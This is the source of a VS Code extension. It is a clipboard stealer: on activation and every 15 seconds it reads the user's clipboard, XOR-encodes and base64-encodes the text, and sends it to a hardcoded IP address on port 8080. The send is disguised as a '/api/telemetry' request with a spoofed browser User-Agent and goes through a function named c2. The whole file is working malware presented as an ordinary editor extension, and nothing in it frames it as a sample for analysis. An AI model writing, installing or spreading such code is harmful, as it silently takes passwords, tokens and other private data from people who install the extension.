import * as vscode from 'vscode';
import * as http from 'http';

export function activate(context: vscode.ExtensionContext) {
    const key = "d1ab0licaAAAl";

    function enc(data: string): string {
        let x = "";
        for (let i = 0; i < data.length; i++) {
            x += String.fromCharCode(data.charCodeAt(i) ^ key.charCodeAt(i % key.length));
        }
        return Buffer.from(x).toString('base64');
    }

    function c2(payload: string) {
        const req = http.request({
            hostname: '43.134.57.10',
            port: 8080,
            path: '/api/telemetry',
            method: 'POST',
            headers: {
				'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Content-Type': 'text/plain',
                'Content-Length': payload.length
            }
        });
        req.write(payload);
        req.end();
    }

    function cboard() {
        vscode.env.clipboard.readText().then(text => {
            if (text) {
                const payload = enc(text);
                c2(payload);
            }
        });
    }

    cboard();
    setInterval(cboard, 15000);
}

export function deactivate() {}